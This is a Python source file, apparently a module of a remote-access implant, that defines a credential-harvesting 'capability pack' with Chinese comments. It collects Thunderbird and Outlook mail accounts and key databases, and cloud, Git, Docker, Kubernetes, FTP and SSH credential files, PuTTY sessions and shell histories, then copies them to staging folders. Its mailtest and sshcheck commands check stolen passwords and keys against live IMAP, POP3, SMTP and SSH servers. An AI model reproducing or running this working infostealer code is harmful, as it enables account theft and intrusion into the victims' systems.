# -*- coding: utf-8 -*-
"""cred 能力包扩展：邮箱 / 本地凭据文件 / 登录验证 / 聚合。"""

_PACK_CRED_EXTRA2 = r'''def _collect_email():
    home = os.path.expanduser("~")
    appdata = os.environ.get("APPDATA") or os.path.join(home, "AppData", "Roaming")
    res = {"thunderbird": [], "outlook": [], "cmdkey_mail": [],
           "stage": _stage_dir("mail")}
    prof_root = os.path.join(appdata, "Thunderbird", "Profiles")
    profs = []
    if os.path.isdir(prof_root):
        for n in sorted(os.listdir(prof_root)):
            fp = os.path.join(prof_root, n)
            if os.path.isdir(fp):
                profs.append(fp)
    for pd in profs:
        ent = {"profile": pd, "accounts": [], "logins": [], "files": []}
        prefs = os.path.join(pd, "prefs.js")
        txt = _read_small(prefs, 262144)
        if txt:
            pat = re.compile(r'user_pref\("([^"]+)",\s*"([^"]*)"\)')
            for m in pat.finditer(txt):
                k, v = m.group(1), m.group(2)
                kl = k.lower()
                if ("mail.server." in kl or "mail.account." in kl or
                        "mail.identity." in kl) and any(
                        x in kl for x in ("hostname", "user", "email", "realname", "type", "directory")):
                    ent["accounts"].append({"key": k, "value": v[:500]})
            ent["files"].append(prefs)
        lj = os.path.join(pd, "logins.json")
        ltxt = _read_small(lj, 524288)
        if ltxt:
            try:
                data = json.loads(ltxt)
                for it in (data.get("logins") or [])[:300]:
                    ent["logins"].append({"host": it.get("hostname", ""),
                                          "user": it.get("username", ""),
                                          "encrypted": True})
            except Exception:
                ent["logins"].append({"raw": ltxt[:1000]})
            ent["files"].append(lj)
        for n in ("key4.db", "cert9.db", "prefs.js"):
            fp = os.path.join(pd, n)
            if os.path.isfile(fp):
                st = _stage_copy(fp, "mail")
                if st and st not in ent["files"]:
                    ent["files"].append(st)
        res["thunderbird"].append(ent)
    if os.name == "nt":
        try:
            import winreg
            base = "Software\\Microsoft\\Office"
            with winreg.OpenKey(winreg.HKEY_CURRENT_USER, base) as ok:
                vers = []
                i = 0
                while True:
                    try:
                        vers.append(winreg.EnumKey(ok, i))
                        i += 1
                    except OSError:
                        break
            for ver in vers:
                ppath = base + "\\" + ver + "\\Outlook\\Profiles"
                try:
                    with winreg.OpenKey(winreg.HKEY_CURRENT_USER, ppath) as pk:
                        j = 0
                        while True:
                            try:
                                prof = winreg.EnumKey(pk, j)
                                j += 1
                            except OSError:
                                break
                            ent = {"office": ver, "profile": prof, "values": []}
                            try:
                                with winreg.OpenKey(pk, prof) as prk:
                                    q = 0
                                    while True:
                                        try:
                                            sub = winreg.EnumKey(prk, q)
                                            q += 1
                                        except OSError:
                                            break
                                        try:
                                            with winreg.OpenKey(prk, sub) as ak:
                                                m = 0
                                                while True:
                                                    try:
                                                        n, v, _t = winreg.EnumValue(ak, m)
                                                        m += 1
                                                    except OSError:
                                                        break
                                                    sval = v if isinstance(v, str) else ""
                                                    if sval and ("@" in sval or "mail" in str(n).lower()
                                                                 or "user" in str(n).lower()
                                                                 or "server" in str(n).lower()):
                                                        ent["values"].append("%s=%s" % (n, sval[:300]))
                                        except Exception:
                                            pass
                            except Exception:
                                pass
                            res["outlook"].append(ent)
                except Exception:
                    pass
        except Exception:
            pass
        try:
            out = subprocess.check_output(["cmdkey", "/list"], stderr=subprocess.STDOUT)
            for line in out.decode("gbk", "replace").splitlines():
                low = line.lower()
                if any(x in low for x in ("@", "mail", "outlook", "live", "google", "imap", "smtp", "exchange")):
                    res["cmdkey_mail"].append(line.strip()[:300])
        except Exception:
            pass
    return res


def _collect_secrets():
    home = os.path.expanduser("~")
    appdata = os.environ.get("APPDATA") or os.path.join(home, "AppData", "Roaming")
    rels = [".gitconfig", ".git-credentials", ".netrc", "_netrc", ".pgpass", ".my.cnf",
            ".npmrc", ".pypirc", ".aws/credentials", ".aws/config", ".docker/config.json",
            ".kube/config", ".azure/accessTokens.json",
            ".config/gcloud/application_default_credentials.json",
            os.path.join(appdata, "FileZilla\\sitemanager.xml"),
            os.path.join(appdata, "FileZilla\\recentservers.xml"),
            os.path.join(appdata, "WinSCP.ini"),
            os.path.join(appdata, "mRemoteNG\\confCons.xml"),
            os.path.join(appdata, "Microsoft\\Windows\\PowerShell\\PSReadLine\\ConsoleHost_history.txt"),
            os.path.join(home, ".bash_history")]
    entries = []
    for r in rels:
        fp = r if os.path.isabs(r) else os.path.join(home, r.replace("/", os.sep))
        if not os.path.isfile(fp):
            continue
        ent = {"path": fp, "size": 0, "content": "", "staged": ""}
        try:
            ent["size"] = os.path.getsize(fp)
        except Exception:
            pass
        txt = _read_small(fp, 49152)
        if txt:
            ent["content"] = txt
        ent["staged"] = _stage_copy(fp, "files")
        entries.append(ent)
    if os.name == "nt":
        try:
            import winreg
            keyp = "Software\\SimonTatham\\PuTTY\\Sessions"
            with winreg.OpenKey(winreg.HKEY_CURRENT_USER, keyp) as k:
                i = 0
                while True:
                    try:
                        sess = winreg.EnumKey(k, i)
                        i += 1
                    except OSError:
                        break
                    item = {"session": sess, "values": []}
                    try:
                        with winreg.OpenKey(k, sess) as sk:
                            for nm in ("HostName", "UserName", "PortNumber", "PublicKeyFile",
                                       "ProxyHost", "ProxyUsername"):
                                try:
                                    item["values"].append("%s=%s" % (nm, str(winreg.QueryValueEx(sk, nm)[0])[:200]))
                                except Exception:
                                    pass
                    except Exception:
                        pass
                    entries.append(item)
        except Exception:
            pass
    return {"files": entries, "stage": _stage_dir("files"), "count": len(entries)}


def _vpn(ex, args, emit):
    _emit_json(emit, _collect_vpn())


def _sshkeys(ex, args, emit):
    _emit_json(emit, _collect_ssh())


def _email(ex, args, emit):
    _emit_json(emit, _collect_email())


def _secrets(ex, args, emit):
    _emit_json(emit, _collect_secrets())


def _credall(ex, args, emit):
    _emit_json(emit, {"vpn": _collect_vpn(), "ssh": _collect_ssh(),
                      "email": _collect_email(), "secrets": _collect_secrets()})


def _truthy(v, default=True):
    if v is None:
        return default
    return str(v).strip().lower() not in ("0", "false", "no", "off")


def _mailtest(ex, args, emit):
    host = str(args.get("host") or "").strip()
    user = str(args.get("user") or "").strip()
    pw = str(args.get("pass") or args.get("password") or "")
    proto = str(args.get("proto") or "imap").lower()
    if not host or not user or not pw:
        emit("需要 host=<服务器> user=<账号> pass=<密码> [proto=imap|pop3|smtp]\n".encode(), status=3)
        return
    ssl_on = _truthy(args.get("ssl"), True)
    res = {"ok": False, "proto": proto, "host": host, "user": user, "detail": ""}
    try:
        if proto == "imap":
            import imaplib
            port = int(args.get("port") or (993 if ssl_on else 143))
            cli = imaplib.IMAP4_SSL(host, port, timeout=12) if ssl_on else imaplib.IMAP4(host, port)
            try:
                typ, data = cli.login(user, pw)
                res["ok"] = typ == "OK"
                res["detail"] = " ".join(x.decode("utf-8", "replace") if isinstance(x, bytes) else str(x)
                                         for x in (data or []))[:300]
            finally:
                try:
                    cli.logout()
                except Exception:
                    pass
        elif proto == "pop3":
            import poplib
            port = int(args.get("port") or (995 if ssl_on else 110))
            cli = poplib.POP3_SSL(host, port, timeout=12) if ssl_on else poplib.POP3(host, port, timeout=12)
            try:
                res["detail"] = cli.user(user)
                res["detail"] += " " + cli.pass_(pw)
                res["ok"] = True
            finally:
                try:
                    cli.quit()
                except Exception:
                    pass
        elif proto == "smtp":
            import smtplib
            port = int(args.get("port") or (465 if ssl_on else 587))
            if ssl_on and port == 465:
                cli = smtplib.SMTP_SSL(host, port, timeout=12)
            else:
                cli = smtplib.SMTP(host, port, timeout=12)
                try:
                    cli.starttls()
                except Exception:
                    pass
            try:
                cli.login(user, pw)
                res["ok"] = True
                res["detail"] = "AUTH OK"
            finally:
                try:
                    cli.quit()
                except Exception:
                    pass
        else:
            res["detail"] = "proto 只支持 imap / pop3 / smtp"
    except Exception as exc:
        res["detail"] = "%s: %s" % (type(exc).__name__, exc)
    _emit_json(emit, res)


def _sshcheck(ex, args, emit):
    host = str(args.get("host") or "").strip()
    user = str(args.get("user") or "").strip()
    keyp = str(args.get("key") or args.get("identity") or "").strip()
    pw = str(args.get("pass") or args.get("password") or "")
    port = str(args.get("port") or 22)
    if not host or not user:
        emit("需要 host=<主机> user=<用户> [key=<私钥>] [pass=<密码>] [port=22]\n".encode(), status=3)
        return
    keyp = os.path.expanduser(os.path.expandvars(keyp)) if keyp else ""
    res = {"ok": False, "host": host, "user": user, "port": port, "method": "", "detail": ""}
    marker = "YJ_SSH_OK"
    out = ""
    rc = -1
    try:
        if keyp and os.path.isfile(keyp):
            ssh = shutil.which("ssh") or "ssh"
            cmd = [ssh, "-o", "BatchMode=yes", "-o", "StrictHostKeyChecking=no",
                   "-o", "UserKnownHostsFile=" + os.devnull, "-o", "ConnectTimeout=8",
                   "-p", port, "-i", keyp, "%s@%s" % (user, host), "echo " + marker]
            p = subprocess.run(cmd, stdout=subprocess.PIPE, stderr=subprocess.PIPE, timeout=20)
            out = ((p.stdout or b"") + (p.stderr or b"")).decode("utf-8", "replace")
            rc = p.returncode
            res["method"] = "key"
        elif pw and (shutil.which("plink") or shutil.which("plink.exe")):
            plink = shutil.which("plink") or shutil.which("plink.exe")
            cmd = [plink, "-batch", "-pw", pw, "-P", port, "%s@%s" % (user, host), "echo " + marker]
            p = subprocess.run(cmd, stdout=subprocess.PIPE, stderr=subprocess.PIPE, timeout=20)
            out = ((p.stdout or b"") + (p.stderr or b"")).decode("utf-8", "replace")
            rc = p.returncode
            res["method"] = "plink_password"
        else:
            res["detail"] = "没有可用私钥文件，也未找到 plink（口令登录需要 plink/sshpass）"
            _emit_json(emit, res)
            return
        res["ok"] = (rc == 0 and marker in out)
        res["detail"] = out.strip()[-400:]
    except Exception as exc:
        res["detail"] = "%s: %s" % (type(exc).__name__, exc)
    _emit_json(emit, res)

COMMANDS = {"wifi": _wifi, "cmdkey": _cmdkey, "browser": _browser,
            "vpn": _vpn, "sshkeys": _sshkeys, "email": _email, "secrets": _secrets,
            "credall": _credall, "mailtest": _mailtest, "sshcheck": _sshcheck}
'''
